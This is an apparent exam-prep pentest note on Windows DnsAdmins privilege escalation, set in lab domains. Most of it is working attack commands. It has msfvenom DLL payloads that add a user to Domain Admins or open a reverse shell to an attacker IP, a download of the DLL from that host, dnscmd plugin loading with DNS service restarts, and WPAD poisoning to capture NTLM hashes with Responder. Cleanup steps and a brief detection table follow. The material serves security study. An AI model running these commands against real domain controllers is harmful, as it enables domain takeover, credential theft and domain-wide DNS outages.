# 06 — DnsAdmins Privilege Escalation
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WINPE_HUB]]

> [!TLDR]
> **WHEN:** Your user is a member of the `DnsAdmins` group in an Active Directory environment.
>
> **FLOW:** VERIFY MEMBERSHIP → GENERATE MALICIOUS DLL → CONFIGURE `dnscmd` → RESTART DNS SERVICE → SYSTEM/DA
>
> **PRIMARY CHECKS:** `whoami /groups`, `dnscmd.exe`, `sc sdshow DNS`, `ServerLevelPluginDll` registry key
>
> **GOAL:** Leverage DNS server plugin architecture to load a custom DLL as `NT AUTHORITY\SYSTEM`, achieving Domain Admin or full DC compromise.

---

## 🎯 OBJECTIVE

Exploit the `DnsAdmins` group's ability to configure the Windows DNS service. By setting the `ServerLevelPluginDll` registry value via `dnscmd`, you can force the DNS service (which runs as SYSTEM) to load and execute a malicious DLL upon restart.

---

# 🔎 01 — DISCOVERY

## Automated

```powershell
# Check current group memberships
whoami /groups | findstr "DnsAdmins"

# Verify group members (requires AD module)
Get-ADGroupMember -Identity DnsAdmins
```

## Manual

### Service Permission Check

```cmd
# Get current user SID
wmic useraccount where name="%USERNAME%" get sid

# Check DNS service SDDL for RPWP (Start/Stop) permissions
sc.exe sdshow DNS
# Look for your SID or DnsAdmins SID with RPWP rights
```

> [!CHECK]  
> **Look for:**
> - Membership in `DOMAIN\DnsAdmins`.
> - `RPWP` (SERVICE_START and SERVICE_STOP) permissions in the DNS service SDDL.
> - DNS service running on the target (usually a Domain Controller).

---

# 🧭 02 — DECISION TREE

```text
                     DNSADMINS GROUP MEMBER
                          │
                          ▼
                 Generate Malicious DLL
                 (msfvenom / custom C)
                          │
                          ▼
                 Host DLL (HTTP / SMB Share)
                          │
                          ▼
                 Configure DNS Plugin
                 (dnscmd /serverlevelplugindll)
                          │
                          ▼
                 Restart DNS Service
                 (sc stop dns → sc start dns)
                          │
                          ▼
                 DLL Executes as SYSTEM
                          │
                          ▼
                 Verify Escalation (DA / SYSTEM)
                          │
                          ▼
                 CRITICAL: Cleanup & Restore
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — DLL Injection (Primary)

> [!WHEN]  
> You have `DnsAdmins` rights and can place a DLL on the target or a network share accessible by the DC machine account.

### CHECK
```cmd
# Verify you can set the plugin (will fail with Access Denied if not DnsAdmins)
dnscmd.exe /config /serverlevelplugindll C:\temp\test.dll
```

### EXPLOIT
```bash
# 1. Generate Payload (Attack Machine)
# Example: Add user to Domain Admins
msfvenom -p windows/x64/exec cmd='net group "Domain Admins" forend /add /domain' -f dll -o adduser.dll

# Example: Reverse Shell
msfvenom -p windows/x64/shell_reverse_tcp LHOST=172.16.5.200 LPORT=443 -f dll -o rev.dll
```

```powershell
# 2. Download to Target (Target Machine)
Invoke-WebRequest -Uri "http://172.16.5.200/adduser.dll" -OutFile "C:\Users\forend\adduser.dll"
```

```cmd
# 3. Configure DNS to load the DLL (Target Machine)
dnscmd.exe /config /serverlevelplugindll C:\Users\forend\adduser.dll
# OR via UNC path: dnscmd.exe /config /serverlevelplugindll \\172.16.5.200\share\adduser.dll

# 4. Restart DNS Service to trigger execution
sc stop dns
sc start dns
```

> [!WARNING]  
> Restarting the DNS service on a Domain Controller will temporarily disrupt name resolution for the entire domain. This is a **highly destructive** action in production.

---

## Attack Vector 2 — WPAD Poisoning (Alternative/Stealthier)

> [!WHEN]  
> You want to intercept traffic or force authentication without immediately crashing/restarting the DNS service.

### EXPLOIT
```powershell
# 1. Disable the Global Query Block List (allows WPAD resolution)
Set-DnsServerGlobalQueryBlockList -Enable $false -ComputerName <DC_NAME>

# 2. Create a WPAD record pointing to your attacker machine
Add-DnsServerResourceRecordA -Name wpad -ZoneName inlanefreight.local -ComputerName <DC_NAME> -IPv4Address 172.16.5.200
```

### NEXT
Run `responder -I tun0 -A` or `Inveigh` on your attack machine to capture NTLM hashes or proxy traffic from domain clients.

---

# 🧪 04 — VERIFICATION

After the DNS service restarts:

```cmd
# Verify Domain Admin membership (if payload added user)
net group "Domain Admins" /domain

# Verify SYSTEM shell (if reverse shell payload was used)
whoami
whoami /priv
```

> [!SUCCESS]  
> User is added to Domain Admins, or a SYSTEM reverse shell is received.

---

# 🧹 05 — CLEANUP (CRITICAL)

> [!WARNING]  
> **Failure to clean up will leave the DC in a broken state and is a massive forensic red flag.**

### ACTION
```cmd
# 1. Remove the malicious registry key
reg delete \\172.16.5.5\HKLM\SYSTEM\CurrentControlSet\Services\DNS\Parameters /v ServerLevelPluginDll /f

# 2. Restart DNS service cleanly to restore normal operation
sc start dns

# 3. Verify DNS functionality
nslookup localhost
nslookup inlanefreight.local

# 4. (If WPAD was used) Restore Global Query Block List
Set-DnsServerGlobalQueryBlockList -Enable $true -ComputerName <DC_NAME>
Remove-DnsServerResourceRecord -ZoneName inlanefreight.local -RRType A -Name wpad
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
DNSADMINS ESCALATION
│
├── Verify DnsAdmins Membership
├── Generate & Host Malicious DLL
├── dnscmd /config /serverlevelplugindll <PATH>
├── sc stop dns → sc start dns
├── Verify SYSTEM / Domain Admin
└── CLEANUP: reg delete ServerLevelPluginDll → sc start dns
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Check Membership|`whoami /groups \| findstr DnsAdmins`|
|Check DNS Perms|`sc.exe sdshow DNS`|
|Gen Payload|`msfvenom -p windows/x64/exec cmd='net group "Domain Admins" user /add /domain' -f dll -o payload.dll`|
|Set Plugin|`dnscmd.exe /config /serverlevelplugindll C:\path\to\payload.dll`|
|Restart DNS|`sc stop dns` → `sc start dns`|
|Verify Escalation|`net group "Domain Admins" /domain`|
|Cleanup Registry|`reg delete \\ACADEMY-EA-DC01\HKLM\SYSTEM\...\DNS\Parameters /v ServerLevelPluginDll /f`|
|WPAD Disable Block|`Set-DnsServerGlobalQueryBlockList -Enable $false`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|DLL Injection|Event ID 4657 (Registry value modified on `ServerLevelPluginDll`)|Restrict `DnsAdmins` membership; Monitor registry changes|
|Service Restart|Event ID 7036/7040 (DNS service state change)|Alert on DNS service stops outside maintenance windows|
|WPAD Poisoning|Event ID 5156 (Network connection); Unusual DNS queries|Enable Global Query Block List; Monitor for WPAD record creation|
|Execution|Event ID 4688 (`dns.exe` spawning `cmd.exe` or `net.exe`)|Implement Application Control (WDAC/AppLocker) on DCs|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **DnsAdmins is essentially Domain Admin in disguise.** The DNS service runs as SYSTEM and blindly loads whatever DLL path is provided via `dnscmd`. While highly effective, restarting the DNS service on a production Domain Controller is disruptive and noisy. Always prioritize cleanup.

> [!TLDR]  
> **1. Verify DnsAdmins → 2. Host DLL → 3. `dnscmd` config → 4. Restart DNS → 5. Verify → 6. CLEANUP REGISTRY & SERVICE.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WINPE_HUB]]  ·  Manual home → [[README]]

